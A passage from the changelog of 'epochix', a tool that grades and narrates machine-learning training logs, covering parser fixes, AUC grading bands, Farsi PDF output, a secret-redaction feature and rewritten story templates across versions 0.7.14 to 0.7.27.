  `regression` entry that would have graded every MAE on bands written for
  normalised targets. Every entry is commented out now; the values it calls
  built-in are tested against the built-in ones.
- PyYAML is a declared dependency. It was already installed with every
  epochix, through `uvicorn[standard]`.

### Fixed — `precision` and `recall` printed by a training loop

- **`precision` was dropped by every parser.** It was listed as run
  configuration, because Lightning and AMP print the numeric precision under
  that name (`precision=16`). A loop printing `precision=0.55 recall=0.45`
  charted its recall alone, and a Keras bar's `precision: 0.87` vanished. The
  value decides now: a numeric precision is 16 or more, the metric cannot
  exceed 1.
- **A log with only precision and recall had no story.** Neither is a task
  signal or on any task's list of story metrics. A run with no recognised task
  can now be told by a score epochix recognises but no task lists — recall,
  specificity, NDCG — graded on improvement. A learning rate or a gradient
  norm is still not a score.
- **`epochix check` named the wrong thing.** It said a run "is graded on how
  much its loss improved" of a log with no loss, and listed F1 and MAE as the
  way to "a real grade" although both are graded on improvement. It names the
  metric the run is told by, lists metrics that are graded on a fixed scale,
  and says so plainly when nothing in the log can carry a story.

---

## [0.7.27] — 2026-10-02

### Changed — a ROC AUC is graded on its own scale

- **An AUC was graded on how far it had moved, and AUC starts high and moves
  little.** A real LightGBM classifier ending at 0.984 validation AUC was
  graded **C−** for a 2.1% gain from its first reading. ROC AUC has a scale of
  its own — 0.5 is a coin toss whatever the class balance — so `AUC` and
  `val_AUC` now have bands, as R² does. That run grades A+.
- **The bands.** The letters sit on the rule of thumb in Hosmer and Lemeshow's
  *Applied Logistic Regression*: 0.7 acceptable (C−), 0.8 excellent (B−), 0.9
  outstanding (A−). The steps inside a letter are each range cut into thirds
  (C 0.73, C+ 0.77, B 0.83, B+ 0.87, A 0.93, A+ 0.97) — that part is this
  project's judgement. Above 0.5 and below 0.7 is a D; 0.5 itself, which is
  what a constant prediction scores, and anything under it is an F.
- A single AUC reading is now graded; it used to be "I", having nothing to
  measure improvement against.
- PR AUC and F1 are unchanged: their chance level follows the positive class's
  share of the data, so they stay graded on improvement. Whether F1 should
  share accuracy's bands is open in `ROADMAP.md`.
- A `.epochix.yaml` `classification` entry still takes precedence over these
  bands, as it does over every built-in one.

### Fixed — a run that reports F1 has a task, and a story

- **A log reporting only F1 produced no story at all**, and one with F1 and a
  loss was told on the loss. The docs list `f1` as a classification metric,
  but the task classifier did not treat it as a signal, so such a run fell to
  the `custom` task, whose story is told on a loss. F1 is now a classification
  signal — the weakest one, so mAP, IoU or perplexity beside it still decide.
- **`epochix check` told a log containing `val_f1` that it had "No
  task-defining metric (accuracy / mAP / F1 / …)".** It no longer does.

---

## [0.7.26] — 2026-10-01

### Fixed — real PyTorch Lightning and Ultralytics output was misread

Two of the three demos `epochix demo` plays had been written by hand, in the
shape the parsers expected. Recording real runs to replace them showed what
that had hidden.

- **A real PyTorch Lightning log produced nothing** — no metric, no frame, no
  architecture. The parser accepted only `Epoch 3/10:`, which Lightning does
  not print; it prints `Epoch 3:`, counting from 0, and the universal parser
  skips progress bars by design. Lightning's own bar is now read, with the
  epoch it belongs to: the bar for epoch N carries the results logged at the
  end of the epoch before it, and the last epoch's results arrive on a redraw
  of its own line. `v_num` and the stopping condition are not metrics; the
  run's length is taken from `max_epochs` when Lightning reports it. A
  hand-written `Epoch 3/10:` tqdm loop reads as before.
- **Lightning's model summary was not read** in its current forms — a `Mode`
  column since 2.2, a boxed table with FLOPs in 2.6. All are read now.
- **A real Ultralytics run was told as a segmentation run on one reading.**
  Ultralytics prints its whole configuration on one line, and `iou=0.7`, a
  threshold, was taken as the run's IoU. A line of a dozen or more assignments
  whose values are not all numbers is a settings dump and carries no metric
  (an argparse `Namespace(...)` too).
- **The validation of `best.pt` after training was counted as another epoch**:
  a 3-epoch run was told "after 4 epochs". It is a second measurement of an
  epoch already told, and is no longer read as one.
- **The VS Code extension drew no model for Lightning or Ultralytics runs** —
  its architecture reader knew Keras and `print(model)` only. It reads both
  now, and replays Python's answer for every log in the corpus.

### Fixed — real Keras 3, Hugging Face and LightGBM output was misread

The same exercise for the other libraries: train something real, keep the
console output, read it. XGBoost read correctly. The others did not.

- **Keras 3 written to a file gave dozens of readings per epoch.** Redirected,
  Keras prints every progress update on its own line, and each partial bar
  (`12/43 ━━━ … accuracy: 0.1172`) was taken as a reading; it also prints the
  finished bar twice when there is validation data. One reading per epoch is
  kept, from the finished bar, in Keras 2's `[====]` layout, Keras 3's `━━━`
  and `verbose=2`'s single line alike.
- **A real Hugging Face `Trainer` log produced no metric at all.** transformers
  5 prints its numbers as strings (`{'loss': '1.925', 'epoch': '1'}`) and only
  bare numbers were accepted. Quoted numbers are read; `eval_runtime` and the
  per-second rates are not metrics; and the end-of-run summary, whose
  `train_loss` is the run's *average*, is no longer an extra reading.
- **A LightGBM classifier's story was told on its training AUC.** Both
  `AUC` and `val_AUC` were in the log and the training one was preferred; the
  validation metric is now chosen first, as for accuracy (`val_f1` likewise).
- **LightGBM's `best gain: -inf` raised a divergence warning.** It is a tree
  that could not be split, not a metric gone non-finite. Only a name the run
  has logged as a metric, or one Epochix knows, counts.
- **LightGBM's early-stopping summary was read as one more round.** The line
  after `Early stopping, best iteration is:` repeats the best round.
- **A line a parser has recognised and declined is not handed to the fallback
  parsers.** The Keras parser skipping a partial bar was undone by the
  universal parser reading the same line.

### Fixed — warnings say what was measured, and are withdrawn when it stops being true

- **The plateau warning said the model "has stopped finding new patterns"**
  beside a grade card reading "still improving at the last reading". It now
  states its measurement — the metric moved less than 1% over the last 5
  readings — and is withdrawn when that is no longer so, as the overfit
  warning already was. It can fire again.
- **The overfit warning states its measurement too**: validation loss rose
  twice in a row while training loss fell, so the model *may* be memorising.
- **Scrubbing back through a run showed the final warnings over every epoch** —
  "progress has slowed" above epoch 1. The strip shows what stood at the epoch
  being viewed.
- **The Markdown report listed a withdrawn warning, and then its withdrawal**,
  both under a warning sign. It lists the warnings that stand at the end.
- **The sentence under the grade said every grade came from fixed
  thresholds.** A metric with no fixed scale — any loss, an AUC — is graded on
  how far it improved since its first reading, and the sentence now says so.

### Changed — the bundled demos are recorded runs

- **`epochix demo keras` and the extension's "Try a Demo Run" are Keras's own
  output.** They were real training runs whose script printed Keras 2's lines
  itself; they are now Keras 3's progress bar and model summary, unedited.
- **`epochix demo` (seq2seq) and `epochix demo yolov8` are real runs**: a GRU
  encoder-decoder with attention translating French to English with PyTorch
  Lightning, and YOLOv8n fine-tuned on COCO128 with Ultralytics. Their logs
  are the libraries' console output, byte for byte, with the scripts that
  produced them in `demo/`. The ones they replace were written by hand
  ("Instances 12345"). `demo/README.md` says which logs are recordings and
  which are format samples for the tests.

### Fixed — machine paths in two fixtures

- A byte-exact Ultralytics capture and an offline W&B run in `tests/fixtures`
  had been recorded from a scratch folder and carried its full path, Windows
  user name included. Both are recorded again from a neutral folder (the W&B
  one with its machine metadata off), and a test now checks every tracked
  file, binary ones too, for a user's profile path.

## [0.7.25] — 2026-10-01

### Changed — a story sentence says only what the run's numbers support

The phase stories were written as flavour and filled with real numbers. The
numbers were always from the log; the words around them were not. They claimed
outside standards ("near-expert performance", "competition-grade", "clinical
precision", "ready to ship", "indistinguishable from real"), invented specifics
("the model handles glasses, makeup, and partial occlusion", "distinguishes car
from bicycle, cat from dog" — and "the model sees faces but not people", told
about the bundled *fingerprint* demo), and stated things that could be false
for the run ("the gap between train and val narrows", "loss curves bend
downward", "only one direction from here").

- **All 135 phase templates are rewritten**, in English, French and Farsi. A
  sentence now states the reading, names the phase, and asserts only what the
  engine's own rules guarantee while that story is told: that the value is at
  or within 1% of the run's best so far, and how far the phase's threshold
  puts it from where it started — "three quarters of the way to a perfect
  score, or more" for a score in the mastering phase, "down at least three
  quarters from its first reading" for an error. A metric Epochix does not
  recognise is only named. `tests/unit/test_story_claims.py` checks those
  quantities against the engine's thresholds over a grid of runs, so changing
  a threshold fails the sentences that state it.
- **A change is told in the reading's own unit.** "accuracy 70.7%, a change of
  +0.0545" is now "a change of +5.5 points" (`{delta_pct}`, both engines).
- The past-peak story no longer says the model "has passed its peak" — a later
  epoch can beat it, and on the ResNet-18 run one did; it says the run is
  below its best so far.
- In the plain-English panel, "Started · knew little" and "Learned · found the
  patterns" read the same for every run; they state the first reading and the
  change since. "Gets about 10 in 10 right" appeared at 95.1%; the meter no
  longer rounds up to ten below 99.5%.
- The README's hero GIF was a July recording of a different run ("Fashion-MNIST
  CNN") beside text describing the bundled Keras demo, and the social preview
  showed "the model thinks like an expert". Both are re-recorded from the
  bundled demo on this version's dashboard, by stepping its epoch scrubber.

### Fixed — two panels gave one run opposite verdicts

- **The same train/validation gap was "overfitting" on one card and "a small
  gap, so it learned the real patterns" on the panel beside it.** On the real
  ResNet-18 run (99.2% training accuracy, 93.9% validation, validation loss at
  its lowest on the last epoch) the diagnostics card read "Overfitting — it
  memorises training data more than it learns" under a red alert, from the
  loss gap; the plain-English panel read the opposite, from the accuracy gap.
  Neither follows from the numbers: a gap alone shows neither memorising nor
  its absence, and overfitting is validation getting worse while training
  still improves. The gap is now read once (`frontend/src/generalisation.js`)
  from its size and from where validation is heading, and both panels say the
  same thing — here, "better on training data than on new data; validation is
  still improving, so the gap is not costing it yet". "Overfitting" is said
  when validation has passed its best, with the epoch it peaked at.
- **The student analogy says what it stands for**: "the questions it practised
  on (training data)" and "questions it had never seen (validation data)",
  where it said "practice questions" and "the real test" — validation data is
  not a test set. Its bold numbers no longer break the sentence into columns.
- **A ResNet-18 was captioned "12 layers".** The count is of what is drawn — a
  stem, eight residual blocks, a classifier — so it reads "12 modules"; only a
  list of plain layers is counted as layers.

## [0.7.24] — 2026-09-30

### Fixed — found by running a real ResNet-18 on CIFAR-10 through it

Every demo is a small model. A standard benchmark run — ResNet-18, 30 epochs,
93.9% validation accuracy, now in the test corpus with the script that
produced it — showed the dashboard contradicting itself.

- **A warm-up blip was reported as overfitting, for good.** Validation loss
  rose twice while the one-cycle learning rate climbed, then set a new best
  the next epoch and fell to its lowest at the last one. The warning fired at
  epoch 5 and stood to the end, telling the reader to "stop at the best
  validation epoch" — epoch 30 — while the plain-English panel below said the
  model had learned rather than memorised. Both engines now withdraw the
  warning when validation loss beats its best from before the rise, and let
  it fire again if the run really does overfit later.
- **A `print(model)` architecture listed stages and the blocks inside them**:
  "Conv2d + BatchNorm2d + Sequential + BasicBlock ×2 + Sequential + …". Only
  the top level counts now, with `Sequential`/`ModuleList` opened one level,
  so a ResNet-18 reads as it is built: a stem, eight residual blocks, a
  classifier. PyTorch's folded repeats (`(0-3): 4 x TransformerEncoderLayer`)
  were skipped entirely; they are kept.
- **The extension labelled layers from a hand-kept subset** of the Python
  table (no ResNet, VGG or YOLO entries) and kept trivial layers the Python
  side drops. The table is generated from Python now, and both engines are
  pinned to Python's answers on every `print(model)` shape in the tests.
- **A planned learning-rate decay filled the warning strip** with three amber
  warnings. A learning-rate drop is not a problem; the strip shows problems,
  and the learning-rate chart shows the schedule.
- **A metric printed after the story's metric on a line counted for the
  next epoch.** The engine built a frame when the story's metric arrived and
  read the rest from history, so on `... val_accuracy=0.9357 lr=0.00442` the
  learning-rate drop at epoch 28 reported the epoch 26 -> 27 change, the last
  line's never reached any frame, and a log printing `val_acc` before
  `val_loss` had its overfit check a line late. The pipeline now hands the
  engine each line whole (`StoryEngine.process_line`); the extension's engine
  already worked a line at a time, and both agree in the tests.
- **A warning message could name an object key in the dashboard** (CodeQL
  js/remote-property-injection, found on this release's pull request before
  it shipped). Warning text comes from log files; the kinds are kept in a
  `Map` now.
- The grade was shown three times in one card; the stat tile repeating the
  large letter above it is gone. The learning-curve legend sat on the spot a
  good run's curve ends, and its loss label ran off the edge; it has its own
  row above the plot.

### Fixed — docs

- **A Windows contributor's first command failed.** CONTRIBUTING.md opened
  with `cd frontend && npm ci && npm test`, and Windows PowerShell 5.1 rejects
  `&&`. Every shell example is one command per line now, and a test fails if
  one chains with `&&` again.

## [0.7.23] — 2026-09-30

### Fixed — found by installing from PyPI and using it as a newcomer

- **`epochix --version` failed.** It was handed to `run`, which answered "No
  such option: --version" under a "Usage: epochix run" banner. It prints the
  version now (`-V` too).
- **Giving `epochix` a folder instead of a log file** crashed with a Python
  traceback (a `PermissionError` on Windows) and left a run stuck "in
  progress" in `epochix list` for good. It is refused up front, with a
  one-line message, before anything is stored; the same goes for `--tail` and
  the SDK's `parse()`, which raises `IsADirectoryError`.
- **`epochix doctor` could report the wrong version** — that of an older copy
  installed beside the one running. It reports the running one.
- **The CLI reference left out three commands**: `doctor`,
  `import-tensorboard` and `import-wandb`. They are documented, with
  `--version`, and a test now fails if a command is missing from it.

## [0.7.22] — 2026-09-29

### Fixed

- **Piped or redirected output on Windows was garbled.** Python writes a
  Windows pipe in the ANSI codepage (cp1252) and whatever reads it decodes
  with its own, so `epochix demo | Out-File demo.txt` turned every "·" and "—"
  into junk. Redirected output on Windows is now UTF-8, so a Farsi run name
  survives, and Epochix's own decorations (dots, dashes, arrows) are written
  as ASCII, so they read cleanly in any codepage. A terminal is unchanged, and
  an encoding you set yourself with `PYTHONIOENCODING` or `PYTHONUTF8` wins.

## [0.7.21] — 2026-09-29

### Removed — the Claude artifact

- **`src/epochix/_artifacts/epochix.artifact.jsx` is withdrawn**, with its
  README section. It was a third, hand-written engine last touched in 0.3.0:
  it graded regression and generative runs on perplexity bands, had no notion
  of a metric's direction, and animated neuron "activations" from
  `Math.random()`. Anyone following the README could get a different grade
  from the product for the same log. Rebuilding it would mean generating it
  from the Python engine's tables, as the VS Code extension's engine is now.

### Fixed — what a visitor meets outside the code

- **Every GitHub release had an empty body** — all 136. The "Latest" link on
  the repository opened a page with files and no words. All are now filled
  from their CHANGELOG sections (five early ones that never had a section say
  so), and the release workflow publishes the version's section as its notes
  from now on — `scripts/release_notes.py`, failing the release if the
  section is missing.
- **Three README links were broken on PyPI** (the licence, CONTRIBUTING and
  the demo's source), because PyPI resolves relative links against pypi.org.
  They are absolute now.
- **A link to epochix.dev unfurled as a bare title** on LinkedIn, Slack or X:
  the docs site had no link-preview tags. Every page now carries Open Graph
  and Twitter tags with a preview image.
- **The social preview image was cropped mid-sentence** and half empty. It is
  regenerated from the real dashboard on the real Keras demo run
  (`asset/epochix_social.png`, 1280x640 at 2x).
- Added a `CODE_OF_CONDUCT.md` (the Contributor Covenant 2.1, by reference,
  with a private reporting route) and a pull-request template carrying the
  project's gate.

## [0.7.20] — 2026-09-29

### Fixed — nothing leaves your machine, and the Keras demo is a real run

- **The dashboard fetched its fonts from Google.** Every dashboard, every
  exported HTML report and every VS Code panel requested DM Sans and
  Instrument Serif from fonts.googleapis.com — in a product that says it runs
  locally and sends nothing. Both fonts (SIL OFL 1.1) are bundled now and
  inlined into the stylesheet by every build, so an exported report carries
  its fonts and works offline; the VS Code webview's CSP admits fonts only as
  `data:` URIs. The browser suite now asserts, in Chromium, Firefox and
  WebKit, that the dashboard makes no request off the machine and that an
  exported report opened with the network cut still draws its own fonts. The
  licence texts ship beside the built dashboard, credited in `NOTICE`.
- **`epochix demo keras` played a hand-written log.** It skipped epochs 6, 7,
  9, 11, 13, 14, 16, 17 and 19, and its model summary was one Keras cannot
  print — a Dense layer straight after a pooling layer, with no Flatten. It is
  now a real run: a small CNN trained on scikit-learn's handwritten digits by
  `demo/keras_image_classifier_source.py`, every epoch and every number
  (timings included) from the actual optimisation, reproducible with the same
  seed. The README's example follows it.
- **The package's copy of the demos was tied to nothing.** `epochix demo`
  plays `src/epochix/_demos/`, while the README, the tests and the corpus read
  `demo/`; regenerating one would have left the other playing the old log.
  A test now fails if any packaged demo differs from its original.

## [0.7.19] — 2026-09-29

### Fixed — the front page told the product's one rule a lie

A launch-readiness pass, reading everything a first visitor meets:

- **The README's headline example was invented.** "⚡ Mastering phase — Grade
  B+ … the network has stopped memorising and started generalising" — no
  version of the engine could produce it: epoch 7 of 20 is *learning*, and no
  template contains those words. It is now the bundled Keras demo, verbatim —
  its last epoch and what Epochix says about it — reproducible with
  `epochix demo keras`.
- **The XGBoost example quoted a retired template** — "below the best of
  0.0781" for a log loss that had got *worse* — and the **SDK example
  crashed**: it printed `result.summary`, an attribute `parse()`'s result does
  not have, and used `pl` without importing it. Both replaced with real output
  and working code.
- `tests/unit/test_readme_examples.py` now runs each marked README example
  through the real engine — the quoted story must be one of the phrasings the
  engine chooses between for exactly those numbers — and executes the SDK
  snippet as written. Verified to fail on the old sentence.
- **LICENSE was a paraphrase of Apache 2.0, not its text**, so GitHub listed
  the licence as "Other" while the README, PyPI and the Marketplace all said
  Apache-2.0. Both copies (repository and extension) are now the verbatim
  licence; the copyright line moves to `NOTICE`, which also credits the
  bundled Vazirmatn font (SIL OFL).
- The dashboard's parameter share read "0%" for real layers (896 and 650
  parameters in the demo) beside "100%" for the rest; it reads "<1%" and
  ">99%". The skill radar cut axis names to ten characters ("Val Accura",
  "Generalisa"); they are wrapped whole, grow outward from the plot, and fit
  their panel at phone width.
- `CONTRIBUTING.md` and the README told contributors to run a bare `pytest`,
  which AGENTS.md warns can silently test an installed copy; both use
  `uv run`, as CI does. The stale v0.1 planning list `TASKS.md` is gone from
  the repository root — `ROADMAP.md` and this changelog replaced it long ago.

## [0.7.18] — 2026-09-28

### Changed — the extension grades from the Python engine's own tables

- **The VS Code extension's grading, direction and phase logic was a hand
  copy, and had drifted.** It never got the Python engine's fix for a single
  reading — a bounded metric's first value is read on its own scale rather
  than as zero improvement — so a one-epoch run, or a fit-once result, ended
  its story in the wrong phase (`single_epoch.log`: *learning* where Python
  says *mastering*; a GridSearchCV result: *awakening* where Python says
  *polishing*). It also left the improvement ratio unclamped, and answered a
  made-up 0.05 of progress for a run whose length was unknown.
- Every grading, direction, phase, stall, past-peak and warning threshold is
  now generated from the Python engine (`grading.generated.ts`); the functions
  that read them are ported once, line for line, and replay 2,800 of Python's
  own answers (`grading.golden.json`) — every band edge of every task and
  metric, every metric name's direction, phases, trajectories, grade notes. A
  drift fails a test now. The corpus both engines are held to also pins every
  log's final grade and phase: the extension matches Python on all 39.
- LightGBM's raw `l1` / `l2` names get their direction pinned in the Python
  engine too; only the extension had them.

## [0.7.17] — 2026-09-28

### Added — the comparison as a PDF

- **`epochix compare --format pdf`**, `GET /api/export/compare/pdf` and a
  *Download comparison (.pdf)* button in the comparison view. The Markdown
  comparison carried the explanation and the numbers but no curve, and the
  race GIF carried curves but no explanation; the PDF has the narrative, the
  runs' curves overlaid on one chart, and the table. Runs measured on
  different metrics are not overlaid — the text already refuses to rank them,
  and a chart would rank them anyway, by eye. Farsi comparisons are drawn in
  Farsi with the `pdf` extra and fall back to English, saying why, without it.
  Built from the same comparison as the Markdown, so the two cannot disagree.

### Fixed — comparisons and chart legends

- **With three or more runs, the "no meaningful difference" sentence could
  name the wrong pair.** It quoted the gap between the best and worst runs
  but named the first two runs given. It names the two the gap is between.
- **A long run name in a PDF chart legend ran into the next entry's swatch.**
  Legend entries were fixed 42 mm slots; each is now as wide as its label.

### Fixed — Farsi PDFs scrambled their word order

Found by rendering a Farsi page and reading it; every test passed. Two
faults, present since Farsi PDFs could first be drawn (0.7.15):

- **A Farsi sentence that opened with a run name or a metric was laid out left
  to right.** fpdf2 takes a paragraph's direction from its first strong
  letter, as the Unicode bidi algorithm does, and "{a} و {b} …" or
  "{metric} در دوره …" open with a Latin one — so the Farsi after every
  number came out in reverse. Such a paragraph now begins with a
  right-to-left mark.
- **fpdf2 misplaces text around a zero-width non-joiner**, which written Farsi
  uses in almost every sentence (می‌شود, آن‌ها): the joined pieces were drawn
  in the wrong place, even on a single line. The PDF draws it as a narrow
  no-break space, which keeps the letters unjoined, shows the half-space
  Farsi type uses, and cannot break a line inside the word.

Every Farsi narrative template, message and export label is checked against
fpdf2's own bidi algorithm, and a real Farsi report is rendered with every
string it draws recorded and checked.

### Added — the parameter search on the dashboard

- **The dashboard showed one setting of a GridSearchCV; its reports showed
  all of them.** A *Parameter search* panel now ranks every setting the search
  tried — mean, spread, range and folds, with the one that was charted marked —
  or, for a plain cross-validation, its folds. The section is absent for runs
  without folds. It reads the run's stored folds on load, and a page watching
  a run live receives them with the run's `complete` message. In English,
  Farsi and French.
- **The VS Code extension shows it too, without the Python package.** Its
  engine already collected every setting's folds to pick the winner, and
  never passed the rest on; it now sends them with the panel's `init` and
  the run's summary.
- **One ranking, three places.** The dashboard's JavaScript ranking and the
  reports' Python ranking are held to one fixture generated from Python
  (`tests/fixtures/cv_ranking.json`), so they cannot name different winners.
  A GridSearchCV log joins the corpus both engines are tested against, and
  `corpus_truth.json` now pins every log's fold readings: the extension must
  collect exactly what the Python pipeline stores.

## [0.7.16] — 2026-09-25

### Added — a comparison you can send

- **The comparison view's explanation could not leave the browser.** The race
  GIF carried the curves; the paragraph saying who finished ahead and why —
  or why the runs cannot honestly be ranked — and the numbers behind it
  existed only on screen. It is now a Markdown document: the same narrative,
  and each run's grade, metric, final and best value (with its epoch), epoch
  count and grade note. From `epochix compare <a> <b> [-o file]`,
  `GET /api/export/compare/md?runs=a,b`, and a *Download comparison* button
  beside the race GIF. In English, Farsi and French.
- **`epochix compare` was documented in the quickstart and did not exist.** It
  does now.
- The comparison view's narrative was English whatever language the runs were
  told in; it now uses theirs. The view's own labels — metric, smoothing,
  run count, both download buttons, loading and error text — were English
  literals in every locale and are translated.

### Added — every setting a parameter search tried, in the reports

- **GridSearchCV's comparison never left the terminal.** Fold rows were
  grouped by setting and the winner charted, then everything else the folds
  said was discarded; `epochix check` listed the candidates and no export
  could. The fold readings are now kept on the run, and the Markdown and PDF
  reports carry a *Parameter search* table — every setting, its mean, spread,
  range and fold count, best first, with the one that was charted marked —
  in English, Farsi and French. A plain cross-validation gets a
  *Cross-validation* table of its folds. The JSON export carries the raw
  readings. `check` ranks through the same function, so every surface names
  the same winner.
- The Markdown report's milestone suffix "(epoch N)" was English in every
  locale.

### Added — a grade says when it is provisional

- **An 11-epoch run and a 200-epoch run received equally confident letters.**
  A two-reading run could show an A+ with nothing beside it. A letter now
  carries a note when the log shows it deserves less weight than it looks:
  it rests on **fewer than five readings** of the metric, or the metric was
  **still setting new bests** at the reading it was taken from, so it shows
  where the run got to rather than where it was heading. No confidence
  number is invented for this; both conditions are read straight off the log.
- Shown under the grade on the dashboard (browser and VS Code) and in the
  Markdown and PDF reports, in English, Farsi and French. Stored per frame
  (`story_frames.grade_note`, migration `0003`; existing databases gain the
  column on open), in the JSON export, and computed identically by the VS Code
  extension's engine — the 38-log corpus truth now pins each log's final note
  for both engines.

### Fixed

- The PDF cover's "since best … worse/better" row was English in Farsi and
  French reports; its translations existed and were not used.
- The VS Code extension's engine put the parser's confidence in a line into
  each frame's `confidence`, where the Python engine puts the run's
  advancement. Nothing displayed it, but a JSON export from the extension
  carried the wrong quantity under that name.

### Added — the story says what to do next

- **A run that went wrong now ends with a next step, not only a
  description.** Past its peak: keep the checkpoint from the best epoch and
  use early stopping on the metric. Stalled: check the learning rate, then
  the data pipeline and the label mapping. Diverged: lower the learning rate
  or clip the gradients, and restart from a checkpoint at or before the last
  good epoch. The overfitting and plateau warnings, which described the
  problem and stopped, now say what to try.
- Before this, advice lived inside some narrative variants and not others,
  and the variant is chosen by run id, so whether a reader got a next step
  was luck. The step is now one fixed sentence per state, appended after
  every variant, in English, Farsi and French, identically in the Python
  engine and the VS Code extension's.

### Fixed — an empty dashboard that waited forever (#35)

- **A VS Code dashboard opened with nothing attached read "Waiting for
  training data…" forever.** The extension told the webview every standalone
  panel was live, so a panel opened from the command palette or the shortcut,
  with no log and no terminal feeding it, waited for data nothing would ever
  send. A user reported exactly that screen: "epochs 0", no metric, no task.
  The panel now tells the webview whether anything feeds it, and when nothing
  does it says so and offers **Try the demo**, **Open a log file** and
  **Watch the active terminal** as buttons. A webview message may run only
  those three commands, never an arbitrary one.
- **A log with no metrics in it also claimed data was on its way.** A finished
  run with no frames now says no training metrics were found, and asks for a
  couple of example lines if the log does contain training output.
- The grade arc's own "Waiting for training data…" was drawn in English in
  every locale; it is translated now.

## [0.7.15] — 2026-09-25

### Fixed — documented settings that did nothing

An audit of every setting against the code found five that no code read.

- **`EPOCHIX_SCRUB_SECRETS` was documented — "redact secret-looking strings
  from stored lines" — and implemented nowhere.** A training script that
  printed its W&B key, an `HF_TOKEN` or a database URL had it stored verbatim
  in the raw-line store, and the opt-in LLM fallback sent it to the configured
  provider. It is implemented now (`epochix/scrub.py`: credentials in URLs,
  bearer tokens, `…_API_KEY=`/`password:` assignments, and AWS, GitHub,
  OpenAI/Anthropic, Hugging Face, Slack, Google and JWT token shapes) and **on
  by default**: it only touches the stored or transmitted copy of a line, never
  what the parsers read, and never a plain number.
- **`EPOCHIX_POSTGRES_DSN` and `EPOCHIX_REDIS_URL`** were documented as a
  Postgres store and a Redis hub. Neither exists; a run pointed at Postgres
  went to the local SQLite file. Setting either now stops epochix with an
  error saying so. The `postgres` and `redis` extras, which installed drivers
  nothing imported, are empty aliases.
- **`EPOCHIX_OPEN_BROWSER=false` opened the browser anyway** — every command
  and the SDK called the browser directly. Everything now goes through one
  helper that honours it.
- `EPOCHIX_TELEMETRY` is documented as what it is: there is no telemetry.

### Fixed — reading logs

- **fastai's metric columns were filed as training metrics.** fastai computes
  them on the validation set; a fastai classifier's accuracy is now
  `val_accuracy`, in both engines.
- **A Lightning progress line inside a Keras log was dropped** — the fallback
  was the universal parser alone, which skips progress bars by design. A line
  the run's parser cannot read now gets a look from every other parser, best
  first, in both engines.
- **Stored story frames read back as task "custom"** whatever the run was, in
  every export and API that reads frames. The task is stored with the frame;
  frames from older databases take the run's task.

### Added — Farsi PDFs

- **A Farsi run's PDF is drawn in Farsi.** fpdf2's core fonts are Latin-1, so
  the report fell back to English chrome and left its sentences out. It now
  embeds Vazirmatn (SIL Open Font License, shipped in the package with its
  licence) and shapes the text with uharfbuzz — joined letters, right-to-left
  order, right-aligned pages. `uharfbuzz` is the `pdf` extra
  (`pip install "epochix[pdf]"`); without it the fallback stays, and the cover
  now names that command. English and French reports keep the core fonts.
- **Phase names were English in every report language** — the PDF's phase
  pages and epoch table, and the Markdown summary, printed `Understanding` in a
  French or Farsi report. They come from the same translated catalogue as the
  warnings now; the PDF's "<- best" marker is translated too.

### Performance

- **The universal parser is ~25% faster again** (25k to 31k lines/sec on CI),
  with byte-identical output over 680,021 lines — `contextlib.suppress` around
  every number cost more than the conversion, and the same metric names were
  re-canonicalised on every line. Name lookups are cached pipeline-wide. The
  50k planning target is retired, with the reasoning in ROADMAP.md.

### Fixed — docs

- `ARCHITECTURE.md` described parser detection as "the first 50 lines, or 5
  seconds"; it is 200 lines or 1.5 s of quiet, with the per-line fallback.
- ROADMAP.md lost six sections to an edit in this release's PDF work; restored.

### Fixed — the Alembic migrations

They had fallen behind the schema the store creates (no `milestones` or
`raw_lines` tables, two missing columns). Migration `0002` catches up, and a
test now fails when they disagree.

---

## [0.7.14] — 2026-09-25

### Fixed — what the Python engine reads out of a log

Found by running every log in the repository through the pipeline and
comparing what came out with what the file says. Two fixtures had never been
read by any test.

- **A web server's log got a training story.** "Response sent: 200 OK" and
  "Numbers but no keys: 0.234" were read as metrics, filed under one name,
  "custom", and narrated as a model "past its best, 200.0 → 0.234", graded F.
  A metric whose name we do not recognise now keeps that name — two unknown
  metrics are two series, not one — and a name printed only once is held until
  it recurs, since a single "word: number" is indistinguishable from prose.
- **The fingerprint demo told 50 epochs as one reading.** Its `Epoch 15/50`
  lines win the Keras parser, which could not read the `train_loss=… EER=…`
  lines under them. A line the run's parser cannot read now gets a second look
  from the universal parser, keeping only metrics we recognise, on a scratch
  context so prose cannot move the step axis.
- **The Keras parser read any "word: number" anywhere** — the dataset sizes
  ("Train: 4200 | Val: 800"), and a tqdm timestamp "[00:12<00:00" as a metric
  named `00`. Keras prints metrics as " - name: value"; that is now required,
  and metric names must start with a letter in the universal parser too.
- **Every Keras and Lightning run's first frame was TRAINING accuracy**, and the
  rest validation accuracy: one chart, two series, and the baseline taken from
  the wrong one. A one-epoch run was graded on training accuracy. The engine
  now sees every metric on a line before choosing which one tells the story.
- **Colour codes whose escape byte was lost** (common in saved CI output) became
  part of metric names: `1mloss`, `1maccuracy`.
- **A Hugging Face story left out epoch 1's accuracy.** The task was classified
  on the metrics processed so far, so an `eval_loss, eval_accuracy` line was
  judged on `eval_loss` alone. Classification now sees the whole line.
- **A line read by the fallback parser lost its epoch** (`{'epoch': 3.0}`), so
  the lines after it were stamped with an older one.
- **A JSON `true` was charted as a reading of 1.0** — in Python a bool is an
  int — by the Hugging Face, Accelerate and universal parsers.

### Fixed — the VS Code extension reads logs as the Python engine does

The extension's own engine, used without the Python package, disagreed with
Python on **25 of the 38 logs** in the repository. It narrated metrics named
`using` (a Lightning banner), `summary` (a YOLO model summary), `00` (a tqdm
timestamp) and `Train` (a dataset size); lost every YOLO validation row behind
a preamble; had no fastai parser; recorded a YOLO epoch once per progress-bar
redraw; and graded Hugging Face runs on training loss. It now agrees on all 38.

- Its parsers are ported from Python rather than approximated: the full
  universal parser (qualified splits, two-word names, cross-validation folds,
  constructor masking, progress-bar skipping, holding a once-printed name), the
  Keras, Lightning and Hugging Face fixes, and new fastai and Accelerate
  parsers. The never-metric names and sniff settings are generated from Python.
- One parser per run, chosen on a 200-line sample as in Python, with the
  universal parser reading recognised metrics off lines it cannot — instead of
  "best parser plus universal on every line". A watched terminal settles on
  what it has after 1.5 s of quiet, so a live run still draws as it goes.
- Lines are cleaned as in Python (colour codes, carriage-return redraws), and
  files are read in raw chunks: `readline` split a redraw into separate lines.
- The task is re-classified while it is still unknown, and the story's metric
  is re-chosen line by line with its baseline restarted on a switch — the
  engine had locked both after four metrics.
- Frames now carry the metric they measure, so the dashboard no longer formats
  a `box_loss` frame with `mAP50`'s formatter.
- `epochix-vscode/src/test/suite/corpusParity.test.ts` replays the same
